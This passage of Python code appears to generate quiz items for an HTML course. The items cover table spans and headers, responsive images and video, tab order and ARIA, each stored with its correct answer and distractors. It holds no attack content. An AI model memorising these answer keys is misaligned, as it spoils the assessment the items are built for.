            while (r, c) in occupied:
                c += 1
            placed[label] = (r + 1, c + 1)
            for dr in range(rowspan):
                for dc in range(colspan):
                    occupied.add((r + dr, c + dc))
            c += colspan
    return placed


def lesson9(b, L):
    idx = 8
    # -- output: table cell coordinates with spans
    for i in range(9):
        grids = [
            [[("A", 2, 1), ("B", 1, 1)], [("C", 1, 1), ("D", 1, 1),
                                           ("E", 1, 1)]],
            [[("A", 1, 2), ("B", 1, 1)], [("C", 1, 1)]],
            [[("A", 1, 1), ("B", 2, 1)], [("C", 1, 1), ("D", 1, 1),
                                           ("E", 1, 1)]],
            [[("A", 3, 1)], [("B", 1, 1), ("C", 1, 1), ("D", 1, 1)]],
            [[("A", 1, 2), ("B", 1, 2), ("C", 1, 1)],
             [("D", 1, 1)]],
        ]
        rows = grids[i % len(grids)]
        placed = _table_grid(rows)
        target = list(placed)[i % len(placed)]
        r, c = placed[target]
        html_rows = []
        for row in rows:
            cells = []
            for label, cs, rs in row:
                attrs = ""
                if cs > 1:
                    attrs += f" colspan=\"{cs}\""
                if rs > 1:
                    attrs += f" rowspan=\"{rs}\""
                cells.append(f"<td{attrs}>{label}</td>")
            html_rows.append("  <tr>" + "".join(cells) + "</tr>")
        code = "<table>\n" + "\n".join(html_rows) + "\n</table>"
        correct = f"Row {r}, column {c}"
        wrong = [f"Row {c}, column {r}", f"Row {r + 1}, column {c}",
                 f"Row {r}, column {c + 1}"]
        b.output(L, "out-table-grid", code, correct, D(correct, wrong),
                 "Cells flow left to right, skipping slots occupied by "
                 "rowspan/colspan from earlier cells.",
                 "Simulate the grid placement.", df(idx, i),
                 text=f"In which row/column does cell {target} land "
                      f"(1-based)?")
    # -- output: table semantics
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<table>\n  <caption>Monthly sales</caption>\n"
                    "  <tr><th scope=\"col\">Month</th>"
                    "<th scope=\"col\">Sales</th></tr>\n"
                    "  <tr><td>Jan</td><td>100</td></tr>\n</table>")
            correct, wrong = ("Caption names table; th scope=col headers for columns",
                              ["Caption is a heading landmark",
                               "th is decorative bold",
                               "Invalid caption position"])
            expl = "caption + scoped headers."
        elif variant == 1:
            code = ("<table>\n  <tr><th scope=\"row\">Apples</th>"
                    "<td>10</td></tr>\n"
                    "  <tr><th scope=\"row\">Pears</th><td>7</td></tr>\n</table>")
            correct, wrong = ("Row headers label each row's data",
                              ["Column headers", "Invalid th in body rows",
                               "Headers must be in thead"])
            expl = "scope=row for row headers."
        elif variant == 2:
            code = ("<table>\n  <thead><tr><th>Name</th></tr></thead>\n"
                    "  <tbody><tr><td>Ana</td></tr></tbody>\n"
                    "  <tfoot><tr><td>Total</td></tr></tfoot>\n</table>")
            correct, wrong = ("Header, body, and footer row groups",
                              ["Three tables", "tfoot renders at top",
                               "Invalid grouping"])
            expl = "thead/tbody/tfoot row groups."
        else:
            code = ("<div class=\"table\">\n  <div class=\"row\">"
                    "<span>Name</span><span>Age</span></div>\n</div>")
            correct, wrong = ("Visual table with no table semantics for AT",
                              ["Equivalent to table", "Grid role implied",
                               "Invalid divs"])
            expl = "Div tables lack header/cell relationships."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-table-semantics", code, correct,
                 D(correct, wrong), expl, "Table header association.",
                 df(idx, i + 2), text="What does this markup convey?")
    # -- output: header association for a cell
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<table>\n  <tr><th scope=\"col\">Product</th>"
                    "<th scope=\"col\">Price</th></tr>\n"
                    "  <tr><td>Apple</td><td>$1</td></tr>\n</table>")
            correct, wrong = ("$1 cell's column header is 'Price'",
                              ["Header is 'Product'", "No header association",
                               "Header is 'Apple'"])
            expl = "Column header association by position/scope."
        elif variant == 1:
            code = ("<table>\n  <tr><th id=\"h-name\">Name</th>"
                    "<th id=\"h-age\">Age</th></tr>\n"
                    "  <tr><td headers=\"h-name\">Ana</td>"
                    "<td headers=\"h-age\">30</td></tr>\n</table>")
            correct, wrong = ("Explicit headers attribute links cells to header ids",
                              ["headers is invalid", "Ids must match text",
                               "Only scope works"])
            expl = "headers/id explicit association for complex tables."
        elif variant == 2:
            code = ("<table>\n  <caption>Scores</caption>\n"
                    "  <tr><td>Ana</td><td>90</td></tr>\n</table>")
            correct, wrong = ("Caption present but no header cells: data relationships unclear",
                              ["Fully accessible table",
                               "Caption acts as headers",
                               "Invalid table"])
            expl = "Caption alone doesn't label columns."
        else:
            code = ("<table role=\"presentation\">\n"
                    "  <tr><td>Layout</td><td>Cells</td></tr>\n</table>")
            correct, wrong = ("Layout table: table semantics removed for AT",
                              ["Data table announced", "Invalid role",
                               "Grid widget"])
            expl = "role=presentation strips table semantics (legacy layout)."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-header-assoc", code, correct, D(correct, wrong),
                 expl, "Header-cell relationships.", df(idx, i + 4),
                 text="What is the header relationship?")
    # -- output: responsive table behavior
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<div class=\"table-wrap\" tabindex=\"0\">\n"
                    "  <table>...wide data...</table>\n</div>\n"
                    "/* .table-wrap { overflow-x: auto; } */")
            correct, wrong = ("Table scrolls horizontally in wrapper; focusable for keyboard scrolling",
                              ["Table shrinks columns automatically",
                               "Invalid wrapper", "Table hidden on mobile"])
            expl = "Scrollable region pattern for wide tables."
        elif variant == 1:
            code = ("<table>\n  <tr><th scope=\"col\">Name</th>"
                    "<th scope=\"col\">Email</th></tr>\n"
                    "  <tr><td>Ana</td><td>ana@example.com</td></tr>\n</table>")
            correct, wrong = ("Simple data table; headers announced with cells",
                              ["Layout table", "No semantics without caption",
                               "Invalid th"])
            expl = "Basic accessible data table."
        elif variant == 2:
            code = ("<table>\n  <colgroup><col class=\"name\">"
                    "<col class=\"price\"></colgroup>\n"
                    "  <tr><td>Apple</td><td>$1</td></tr>\n</table>")
            correct, wrong = ("Column styling hooks via colgroup/col",
                              ["Column headers", "Invalid colgroup",
                               "Data grouping"])
            expl = "colgroup styles columns."
        else:
            code = ("<table>\n  <tr><td colspan=\"2\">Wide cell</td></tr>\n"
                    "  <tr><td>A</td><td>B</td></tr>\n</table>")
            correct, wrong = ("First row cell spans both columns",
                              ["Two cells merged visually only",
                               "Invalid colspan", "Row spans two rows"])
            expl = "colspan spans columns."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-table-responsive", code, correct,
                 D(correct, wrong), expl, "Table patterns.",
                 df(idx, i + 1), text="What is the result?")
    # -- mc: table elements
    rows = [
        ("<caption>", "accessible title/description of the table",
         ["table heading landmark", "column header", "footer"]),
        ("<th scope=\"col\">", "header cell for a column",
         ["data cell", "row header", "caption"]),
        ("<td>", "data cell",
         ["header cell", "table row", "caption"]),
        ("<thead>/<tbody>/<tfoot>", "row groups: header, body, footer",
         ["three tables", "column groups", "form groups"]),
        ("colspan", "number of columns a cell spans",
         ["rows spanned", "column width", "cell padding"]),
        ("rowspan", "number of rows a cell spans",
         ["columns spanned", "row height", "cell margin"]),
        ("headers attribute", "explicit header ids for a cell",
         ["column names", "HTTP headers", "heading levels"]),
        ("scope attribute", "whether th heads a row, column, or group",
         ["table size", "cell alignment", "sort order"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-table-elements", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Table vocabulary.", df(idx, i))
    # -- mc pick
    goals = [
        ("tabular sales data", "<table> with caption and th scope headers",
         ["div grid without semantics", "ul of rows",
          "preformatted text"]),
        ("page layout columns", "CSS grid/flex, not layout tables",
         ["table for layout", "frames", "spacer images"]),
        ("complex multi-level headers", "th with scope and/or headers/id association",
         ["td bold cells", "caption only", "div headers"]),
        ("wide table on mobile", "Scrollable wrapper with focusable region",
         ["Shrink font to unreadable", "Hide columns without alternative",
          "Horizontal page scroll"]),
        ("sortable data grid widget", "table with sort buttons in th (aria-sort) or grid pattern if interactive",
         ["divs with click handlers", "select element",
          "list of buttons only"]),
        ("row header for each product", "<th scope=\"row\">Product</th>",
         ["<td><strong>Product</strong></td> as header semantics",
          "<caption> per row", "<th scope=\"col\"> in body row"]),
        ("table title", "<caption> as first child of table",
         ["<h2> inside table", "<title> in table",
          "aria-label only as preferred over caption"]),
        ("summary statistics footer row", "<tfoot> with th/td totals",
         ["caption at bottom", "last tbody row as footer semantics",
          "aside"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-table", f"Best markup for {goal}?", correct,
             wrong, f"The markup is: {correct}.",
             "Data tables need header relationships.", df(idx, i + 3))
    # -- mc facts
    b.facts(L, "mc-table-facts", [
        ("Tables should be used for…",
         "tabular data with row/column relationships",
         ["page layout", "navigation menus", "forms layout always"]),
        ("caption must be…",
         "first child of table",
         ["last child", "inside thead", "outside table"]),
        ("Screen readers in tables let users…",
         "navigate cell by cell hearing headers",
         ["only read linearly", "skip tables",
          "hear only caption"]),
        ("scope=\"colgroup\"/\"rowgroup\"…",
         "headers spanning groups of columns/rows",
         ["invalid values", "styling only", "sort groups"]),
        ("Empty data cells…",
         "should be present (td) to keep grid alignment, not omitted",
         ["omitted always", "replaced with th",
          "invalid"]),
        ("Table summary attribute is…",
         "obsolete in HTML5; use caption/aria-describedby",
         ["required", "caption replacement",
          "header association"]),
        ("Interactive grid (spreadsheet-like) needs…",
         "grid role pattern with keyboard navigation, not plain table",
         ["plain table only", "list", "form"]),
        ("Zebra striping helps…",
         "row tracking visually; not a substitute for headers",
         ["screen readers", "sorting", "validation"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Data table has bold first row but td cells. Fix?",
         "Convert to th scope=col and add caption",
         ["Add CSS bold", "Add aria-label to table only",
          "Use divs"]),
        ("Layout table from legacy page. Modernize with…",
         "CSS grid/flex and semantic landmarks",
         ["role=presentation forever as best practice",
          "Nested tables", "Frames"]),
        ("Complex financial table with merged headers confuses AT. Add…",
         "scope/headers association and caption explaining structure",
         ["More colspan", "Remove headers",
          "Image of table"]),
        ("Mobile table overflows page. Pattern?",
         "overflow-x auto wrapper, focusable, with visible scroll affordance",
         ["font-size 8px", "display none columns",
          "page horizontal scroll"]),
        ("Sortable column header accessibility: use…",
         "button inside th plus aria-sort on the header",
         ["click handler on th only", "link with href=#",
          "select dropdown"]),
        ("Table caption duplicates surrounding heading. Guidance?",
         "Caption can be concise/different; heading + caption both may exist if not redundant",
         ["Remove table", "Duplicate exactly is required",
          "Caption invalid with heading"]),
        ("Empty corner cell in header row: use…",
         "Empty td or th depending on semantics, keep grid intact",
         ["Omit cell", "colspan the next header always",
          "caption"]),
    ])
    # -- tf
    b.truths(L, "tf-tables", [
        ("caption is the table's accessible title.", True,
         "First child of table.", "Table title.", 2),
        ("th scope=col heads a column.", True,
         "Column header.", "Scope direction.", 2),
        ("Layout tables are recommended modern practice.", False,
         "Use CSS layout.", "Data only.", 2),
        ("colspan spans columns; rowspan spans rows.", True,
         "Span directions.", "Span axes.", 2),
        ("Div-based tables give header associations.", False,
         "No table semantics.", "Semantics missing.", 2),
        ("headers attribute links cells to header ids.", True,
         "Explicit association.", "Id references.", 3),
        ("tfoot renders after tbody content.", True,
         "Footer row group.", "Footer group.", 2),
        ("Every data table needs a caption to be valid HTML.", False,
         "Caption recommended, not strictly required for validity.",
         "Recommended, not required.", 3),
    ])
    # -- bug
    bugs = [
        ("<table><tr><td><strong>Name</strong></td><td><strong>Age</strong></td></tr></table>",
         "Use th scope=\"col\" for header cells",
         ["Add caption only", "Quote Name", "Use divs"],
         "Bold td isn't a header.", "Real headers."),
        ("<table><tr><td>Data</td></tr><caption>Sales</caption></table>",
         "Caption must be first child of table",
         ["Remove caption", "Quote Sales", "Add thead"],
         "Caption position.", "Caption first."),
        ("<table><tr><td colspan=\"0\">Wide</td></tr></table>",
         "colspan must be a positive integer (or omit)",
         ["Quote 0", "Use rowspan", "Remove td"],
         "Invalid span value.", "Positive span."),
        ("<table><div><tr><td>Data</td></tr></div></table>",
         "Remove div; rows belong directly in table/row groups",
         ["Add tbody around div", "Quote Data", "Use ul"],
         "Invalid table child.", "Row groups only."),
        ("<table role=\"presentation\"><tr><th scope=\"col\">Name</th></tr></table> /* data table */",
         "Remove role=presentation from data tables; it strips semantics",
         ["Add caption", "Quote Name", "Use td"],
         "Presentation role on data.", "Keep semantics."),
        ("<table><caption>Sales</caption><tr><th scope=\"col\">Month</th></tr><tr><td>Jan</td></tr></table>",
         "Nothing is wrong; captioned table with column header",
         ["Caption invalid", "th needs thead always",
          "td invalid"],
         "Valid table.", "Verify before fixing."),
        ("<th scope=\"column\">Name</th>",
         "scope value is col, not column",
         ["Quote Name", "Use td", "Remove scope as fix"],
         "Invalid scope keyword.", "scope=col."),
        ("<table><tr><th scope=\"col\">A</th><th scope=\"col\">B</th></tr><tr><td>1</td></tr></table>",
         "Add the missing cell (empty td) to keep grid alignment",
         ["Remove header B", "colspan the data cell as always correct",
          "Quote 1"],
         "Missing cell shifts grid.", "Complete the row."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson10(b, L):
    idx = 9
    # -- output: srcset candidate selection (standard rule stated)
    for i in range(9):
        slot = [300, 600, 400, 800, 350][i % 5]
        dpr = [1, 2, 1.5, 1, 3][i % 5]
        candidates = [400, 800, 1200, 1600]
        need = slot * dpr
        chosen = next((c for c in candidates if c >= need), candidates[-1])
        name = ["hero", "banner", "gallery", "product", "article",
                "cover", "feature", "promo", "story"][i]
        srcset = ", ".join(f"{name}-{c}.jpg {c}w" for c in candidates)
        code = (f"<img srcset=\"{srcset}\"\n"
                f"     sizes=\"{slot}px\" src=\"{name}-400.jpg\" "
                f"alt=\"Scene\">")
        correct = f"{name}-{chosen}.jpg"
        wrong = [f"{name}-{c}.jpg" for c in candidates if c != chosen][:3]
        b.output(L, "out-srcset-select", code, correct, D(correct, wrong),
                 f"Needed image width = slot {slot}px x DPR {dpr} = "
                 f"{need:g}px; browser picks the smallest candidate at "
                 f"least that wide (largest if none suffices).",
                 "Slot times DPR, smallest sufficient candidate.",
                 df(idx, i),
                 text=f"The image slot is {slot}px wide and the device "
                      f"pixel ratio is {dpr}. Using the standard "
                      "selection rule, which candidate is chosen?")
    # -- output: sizes evaluation
    for i in range(8):
        viewport = [500, 900, 1400, 700][i % 4]
        # sizes: (max-width: 600px) 100vw, (max-width: 1200px) 50vw, 600px
        if viewport <= 600:
            slot = viewport
        elif viewport <= 1200:
            slot = viewport // 2
        else:
            slot = 600
        stem = ["harbor", "market", "garden", "studio",
                "mountain", "desert", "forest", "coast"][i]
        code = (f"<img srcset=\"{stem}-400.jpg 400w, "
                f"{stem}-800.jpg 800w, {stem}-1600.jpg 1600w\"\n"
                "     sizes=\"(max-width: 600px) 100vw, "
                "(max-width: 1200px) 50vw, 600px\"\n"
                f"     src=\"{stem}-400.jpg\" alt=\"Scene\">")
        correct, wrong = num_options(slot, unit="px")
        b.output(L, "out-sizes-eval", code, correct, wrong,
                 "sizes conditions evaluate in order; first match gives "
                 "the slot width.",
                 "First matching condition wins.", df(idx, i + 2),
                 text=f"At a viewport width of {viewport}px, what slot "
                      "width does sizes compute?")
    # -- output: picture source matching
    for i in range(8):
        viewport = [500, 900, 1400, 700][i % 4]
        variant = i % 2
        if variant == 0:
            stem = ["harbor", "market", "garden", "studio",
                    "mountain", "desert", "forest", "coast"][i]
            code = ("<picture>\n"
                    "  <source media=\"(min-width: 1000px)\" "
                    f"srcset=\"{stem}-wide.jpg\">\n"
                    "  <source media=\"(min-width: 600px)\" "
                    f"srcset=\"{stem}-medium.jpg\">\n"
                    f"  <img src=\"{stem}-small.jpg\" alt=\"Scene\">\n"
                    "</picture>")
            chosen = f"{stem}-wide.jpg" if viewport >= 1000 else \
                f"{stem}-medium.jpg" if viewport >= 600 else \
                f"{stem}-small.jpg"
            correct = chosen
            wrong = [f"{stem}-{x}.jpg" for x in ("wide", "medium",
                     "small") if f"{stem}-{x}.jpg" != chosen]
            text = (f"At a viewport width of {viewport}px, which "
                    "image loads?")
            expl = "First matching source wins; img is the fallback."
        else:
            code = ("<picture>\n"
                    "  <source type=\"image/avif\" srcset=\"hero.avif\">\n"
                    "  <source type=\"image/webp\" srcset=\"hero.webp\">\n"
                    "  <img src=\"hero.jpg\" alt=\"Hero\">\n</picture>\n"
                    "")
            text = ("The browser supports WebP but not AVIF. Which "
                    "image loads?")
            correct = "hero.webp"
            wrong = ["hero.avif", "hero.jpg", "All three download"]
            expl = "Type-based format negotiation skips unsupported types."
        b.output(L, "out-picture-match", code, correct, D(correct, wrong),
                 expl, "First supported matching source.", df(idx, i + 4),
                 text=text)
    # -- output: video/audio/track
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<video controls poster=\"thumb.jpg\" "
                    "preload=\"metadata\">\n"
                    "  <source src=\"movie.mp4\" type=\"video/mp4\">\n"
                    "  <track kind=\"captions\" src=\"en.vtt\" "
                    "srclang=\"en\" label=\"English\">\n</video>")
            correct, wrong = ("Video with controls, poster, metadata preload, English captions track",
                              ["Autoplaying video", "No captions possible",
                               "Invalid track in video"])
            expl = "video/source/track pattern."
        elif variant == 1:
            code = ("<video autoplay muted loop playsinline "
                    "src=\"bg.mp4\"></video>")
            correct, wrong = ("Muted inline autoplay loop (allowed pattern for ambient video)",
                              ["Autoplay with sound", "Invalid attributes",
                               "Requires controls"])
            expl = "Muted autoplay is generally allowed."
        elif variant == 2:
            code = ("<audio controls src=\"song.mp3\">\n"
                    "  Your browser doesn't support audio.\n</audio>")
            correct, wrong = ("Audio player with controls and fallback text",
                              ["Video player", "Autoplay audio",
                               "Invalid fallback"])
            expl = "audio element with fallback content."
        else:
            code = ("<img src=\"hero.jpg\" alt=\"Hero\" loading=\"lazy\" "
                    "fetchpriority=\"high\">")
            correct, wrong = ("Conflicting hints: lazy defers, high priority urges — remove lazy for hero",
                              ["Perfect hero setup", "Invalid attributes",
                               "Loads twice"])
            expl = "Hero/LCP images should load eagerly."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-media-elements", code, correct,
                 D(correct, wrong), expl, "Media element semantics.",
                 df(idx, i + 1), text="What is the result?")
    # -- mc: responsive media facts
    rows = [
        ("srcset w descriptors", "candidate widths for browser selection with sizes",
         ["image heights", "file sizes", "DPR values"]),
        ("sizes attribute", "slot width at breakpoints for srcset selection",
         ["image file sizes", "display size forced",
          "media queries for CSS"]),
        ("x descriptors (2x)", "density candidates for fixed-size images",
         ["width candidates", "zoom levels", "file sizes"]),
        ("<picture>", "art direction/format switching with source elements",
         ["image gallery", "figure replacement",
          "video poster"]),
        ("loading=\"lazy\" on below-fold gallery images",
         "defer offscreen image loading until near the viewport",
         ["load first", "never load", "decode async"]),
        ("<track kind=\"captions\">", "timed text captions for video",
         ["audio track", "subtitle styling",
          "video chapter only"]),
        ("poster attribute", "preview image before video plays",
         ["video thumbnail link", "background image",
          "fallback video"]),
        ("preload=\"metadata\"", "fetch duration/dimensions without full media",
         ["download whole video", "no preload",
          "preload captions"]),
    ]
    for i, (term, correct, wrong) in enumerate(rows):
        b.mc(L, "mc-media-facts", f"{term} means…", correct, wrong,
             f"{term}: {correct}.", "Responsive media vocabulary.",
             df(idx, i))
    # -- mc pick
    goals = [
        ("responsive content image",
         "img with srcset w descriptors + sizes + alt + dimensions",
         ["CSS background for content image",
          "Single huge image for all", "picture required always"]),
        ("art-directed crop on mobile",
         "picture with media sources for different crops",
         ["srcset alone changes crop", "object-fit only as art direction",
          "Two img elements toggled by CSS display as best practice"]),
        ("modern format with fallback",
         "picture source type=avif/webp with img jpeg fallback",
         ["img src=avif only", "CSS background avif",
          "link preload only"]),
        ("accessible video",
         "video controls + captions track + transcript",
         ["Autoplay with sound", "Video without captions",
          "GIF with text"]),
        ("hero LCP image",
         "Eager loading, fetchpriority high, preload if needed, sized candidates",
         ["loading lazy", "decoding async only",
          "CSS background hero always"]),
        ("below-fold gallery images",
         "loading=lazy with dimensions to reserve space",
         ["fetchpriority high on all", "preload all",
          "No dimensions"]),
        ("icon at fixed size retina",
         "srcset with 1x/2x density descriptors or SVG",
         ["w descriptors without sizes", "Huge PNG",
          "CSS background only"]),
        ("audio podcast episode",
         "audio controls with transcript and download link",
         ["video element", "Autoplay audio",
          "Embed without controls"]),
    ]
    for i, (goal, correct, wrong) in enumerate(goals):
        b.mc(L, "mc-pick-media", f"Best markup for {goal}?", correct,
             wrong, f"The markup is: {correct}.",
             "Responsive and accessible media.", df(idx, i + 3))
    # -- mc facts 2
    b.facts(L, "mc-media-advanced", [
        ("Browser srcset choice may consider…",
         "slot size, DPR, network conditions, cached candidates",
         ["alt text", "file name", "page title"]),
        ("sizes default when omitted with w descriptors:",
         "100vw (full viewport width slot)",
         ["auto", "300px", "image natural width"]),
        ("Art direction versus resolution switching:",
         "picture changes crop/content; srcset changes resolution of same image",
         ["identical", "srcset crops", "picture only formats"]),
        ("Captions versus subtitles:",
         "captions include non-speech audio info for deaf viewers; subtitles translate dialogue",
         ["identical", "captions are styling", "subtitles include sound effects always"]),
        ("Autoplay with sound is…",
         "blocked by browsers generally; muted autoplay allowed",
         ["always allowed", "required for hero",
          "allowed with controls"]),
        ("Video preload=none…",
         "defers media download until play (poster may show)",
         ["preloads metadata", "downloads all",
          "disables controls"]),
        ("Image aspect-ratio reservation prevents…",
         "layout shift (CLS) while loading",
         ["slow download", "blur", "cropping"]),
        ("fetchpriority is a hint that…",
         "influences download priority relative to other resources",
         ["forces preload", "blocks rendering",
          "replaces srcset"]),
    ])
    # -- scenarios
    b.scenarios(L, "mc-scenarios", [
        ("Mobile downloads desktop-size hero. Fix?",
         "srcset/sizes with smaller candidates or picture art direction",
         ["CSS width smaller only", "loading lazy",
          "Compress alt text"]),
        ("srcset images always pick largest. Check…",
         "sizes attribute missing/wrong (defaults 100vw) or candidates too small",
         ["Alt text", "File names", "Decoding"]),
        ("Video captions missing for deaf users. Add…",
         "track kind=captions with WebVTT plus transcript",
         ["Title attribute", "Poster text",
          "Autoplay"]),
        ("GIF animation heavy and inaccessible. Replace with…",
         "Muted looping video with pause control / reduced-motion respect",
         ["Larger GIF", "Autoplay video with sound",
          "CSS animation of images"]),
        ("Background hero image is LCP and discovered late. Improve?",
         "Use img with fetchpriority/preload or preload the background",
         ["Lazy load it", "Hide until load",
          "Smaller alt"]),
        ("Images below fold block bandwidth. Use…",
         "loading=lazy with dimensions",
         ["fetchpriority high", "preload all",
          "display none"]),
        ("Picture source order wrong: small source matches first always. "
         "Fix?",
         "Order sources from largest/most specific condition first (first match wins)",
         ["Browser picks best match regardless of order",
          "Add sizes", "Remove img fallback"]),
    ])
    # -- tf
    b.truths(L, "tf-media", [
        ("srcset + sizes enables resolution switching.", True,
         "Browser picks candidate.", "Responsive candidates.", 2),
        ("picture is for art direction/format switching.", True,
         "Source selection.", "Art direction.", 2),
        ("loading=lazy suits hero LCP images.", False,
         "Delays largest content.", "Eager hero.", 2),
        ("track element adds captions to video.", True,
         "Timed text tracks.", "Captions track.", 2),
        ("sizes defaults to 100vw with w descriptors.", True,
         "Full-width slot assumption.", "Default slot.", 3),
        ("Autoplay muted video is generally allowed.", True,
         "Ambient video pattern.", "Muted autoplay.", 2),
        ("Browser always picks smallest srcset candidate.", False,
         "Picks sufficient for slot/DPR.", "Sufficient candidate.", 3),
        ("poster shows before video playback.", True,
         "Preview frame.", "Poster image.", 2),
    ])
    # -- bug
    bugs = [
        ("<img srcset=\"a.jpg 400w, b.jpg 800w\" src=\"a.jpg\" alt=\"Scene\"> /* slot is 300px, downloads huge */",
         "Add sizes describing the slot, e.g. sizes=\"300px\" or responsive sizes",
         ["Remove srcset", "Quote alt", "Add loading"],
         "Missing sizes defaults 100vw.", "Sizes slot."),
        ("<picture><source srcset=\"wide.jpg\" media=\"(min-width: 600px)\"><source srcset=\"huge.jpg\" media=\"(min-width: 1200px)\"><img src=\"small.jpg\" alt=\"S\"></picture>",
         "Order sources largest first; first match wins so huge never loads",
         ["Browser picks largest match", "Remove img",
          "Quote media"],
         "Source order matters.", "First match wins."),
        ("<video src=\"movie.mp4\" autoplay></video> /* with sound, blocked */",
         "Add muted (and playsinline) for autoplay, or require user play with controls",
         ["Add loop only", "Quote movie", "Remove src"],
         "Autoplay policy.", "Muted autoplay."),
        ("<img src=\"hero.jpg\" alt=\"Hero\" loading=\"lazy\">",
         "Remove lazy from hero/LCP image; consider fetchpriority=high",
         ["Add decoding async as fix", "Quote Hero",
          "Shrink alt"],
         "Lazy hero delays LCP.", "Eager hero."),
        ("<track src=\"en.vtt\" kind=\"captions\"> /* outside video */",
         "track must be inside video/audio element",
         ["Quote en.vtt", "Add controls", "Use source"],
         "Track placement.", "Inside media."),
        ("<img srcset=\"a.jpg 1x, b.jpg 2x\" sizes=\"300px\" src=\"a.jpg\" alt=\"Icon\">",
         "Nothing is wrong; density descriptors (sizes ignored with x descriptors)",
         ["x descriptors invalid", "sizes required with x",
          "src must be largest"],
         "Valid density srcset.", "Verify before fixing."),
        ("<video controls><source src=\"movie.webm\" type=\"video/mp4\"></video>",
         "Fix type to video/webm or remove type; wrong type may skip source",
         ["Quote movie", "Add poster", "Remove controls"],
         "MIME type mismatch.", "Correct type."),
        ("<img src=\"photo.jpg\" alt=\"Photo\"> /* layout shift */",
         "Add width/height attributes (or aspect-ratio CSS)",
         ["Add loading lazy as shift fix", "Quote Photo",
          "Remove alt"],
         "No reserved space.", "Dimensions reserve."),
    ]
    for i, (code, correct, wrong, expl, hint) in enumerate(bugs):
        b.bug(L, "bug-fix", "What is the fix for this HTML?", code,
              correct, wrong, expl, hint, df(idx, i + 5))


def lesson11(b, L):
    idx = 10
    # -- output: tab order computation
    for i in range(9):
        cases = [
            ([("A", 0), ("B", 0), ("C", 0)], ["A", "B", "C"]),
            ([("A", 2), ("B", 1), ("C", 0)], ["B", "A", "C"]),
            ([("A", -1), ("B", 0), ("C", 0)], ["B", "C"]),
            ([("A", 0), ("B", 3), ("C", 1), ("D", 0)],
             ["C", "B", "A", "D"]),
            ([("A", 1), ("B", 1), ("C", 0)], ["A", "B", "C"]),
        ]
        items, order = cases[i % len(cases)]
        labels = {"A": "Save", "B": "Cancel", "C": "Help", "D": "Print"} \
            if i >= 5 else {n: n for n in "ABCD"}
        items = [(labels[n], t) for n, t in items]
        order = [labels[n] for n in order]
        code = "\n".join(
            f"<button tabindex=\"{t}\">{name}</button>"
            if t != 0 else f"<button>{name}</button>"
            for name, t in items)
        correct = " → ".join(order)
        wrong = [" → ".join(n for n, _ in items),
                 " → ".join(reversed(order)),
                 " → ".join(sorted(order, reverse=True))]
        b.output(L, "out-tab-order", code, correct, D(correct, wrong),
                 "Positive tabindex values come first in ascending order, "
                 "then tabindex=0/natural focusables in DOM order; "
                 "tabindex=-1 is focusable only programmatically.",
                 "Positive first, then DOM order.", df(idx, i),
                 text="What is the keyboard tab order?")
    # -- output: accessible name precedence
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<button aria-label=\"Close dialog\">×</button>")
            correct, wrong = ("Accessible name: 'Close dialog'",
                              ["Name: ×", "No name", "Name: button"])
            expl = "aria-label names icon-only controls."
        elif variant == 1:
            code = ("<span id=\"lbl\">Billing address</span>\n"
                    "<input aria-labelledby=\"lbl\">")
            correct, wrong = ("Accessible name: 'Billing address' from referenced element",
                              ["No name without label element",
                               "Name: input", "Invalid aria"])
            expl = "aria-labelledby references naming element."
        elif variant == 2:
            code = ("<button aria-label=\"Save\" >Save document</button>")
            correct, wrong = ("Accessible name: 'Save' (aria-label overrides content; mismatch can confuse voice control)",
                              ["Name: Save document", "Name: both",
                               "Invalid combination"])
            expl = "aria-label overrides visible text; keep them matching "
            expl += "for voice control (label-in-name)."
        else:
            code = ("<div role=\"button\" tabindex=\"0\">Submit</div>")
            correct, wrong = ("Focusable with button role, but Enter/Space handling must be added manually",
                              ["Fully native button behavior",
                               "Not focusable", "Invalid role"])
            expl = "Custom widgets need keyboard handlers; native button "
            expl += "is preferred."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-accessible-name", code, correct,
                 D(correct, wrong), expl, "Name computation.",
                 df(idx, i + 2), text="What is the accessible result?")
    # -- output: ARIA states
    for i in range(8):
        variant = i % 4
        if variant == 0:
            code = ("<button aria-expanded=\"false\" "
                    "aria-controls=\"menu\">Menu</button>\n"
                    "<div id=\"menu\" hidden>...</div>")
            correct, wrong = ("Collapsed disclosure button controlling hidden menu",
                              ["Expanded menu", "Invalid aria-controls",
                               "Menu visible"])
            expl = "aria-expanded/controls disclosure pattern."
        elif variant == 1:
            code = ("<button aria-pressed=\"true\">Bold</button>")
            correct, wrong = ("Toggle button in pressed/on state",
                              ["Expanded button", "Checked checkbox",
                               "Invalid on button"])
            expl = "aria-pressed for toggle buttons."
        elif variant == 2:
            code = ("<div role=\"alert\">Payment failed</div>")
            correct, wrong = ("Assertively announced to screen readers when it appears",
                              ["Modal dialog", "Tooltip",
                               "Ignored by AT"])
            expl = "role=alert live region."
        else:
            code = ("<input type=\"text\" aria-invalid=\"true\" "
                    "aria-describedby=\"err\">\n"
                    "<p id=\"err\">Required field</p>")
            correct, wrong = ("Invalid state communicated with linked error text",
                              ["Validation triggered by aria-invalid",
                               "Error hidden from AT",
                               "Invalid attributes"])
            expl = "aria-invalid plus describedby."
        code, correct, wrong, expl = _vary(code, correct, wrong, expl, i)
        b.output(L, "out-aria-states", code, correct, D(correct, wrong),
                 expl, "ARIA state semantics.", df(idx, i + 4),
                 text="What does assistive technology convey?")
    # -- output: keyboard interaction patterns
    for i in range(8):
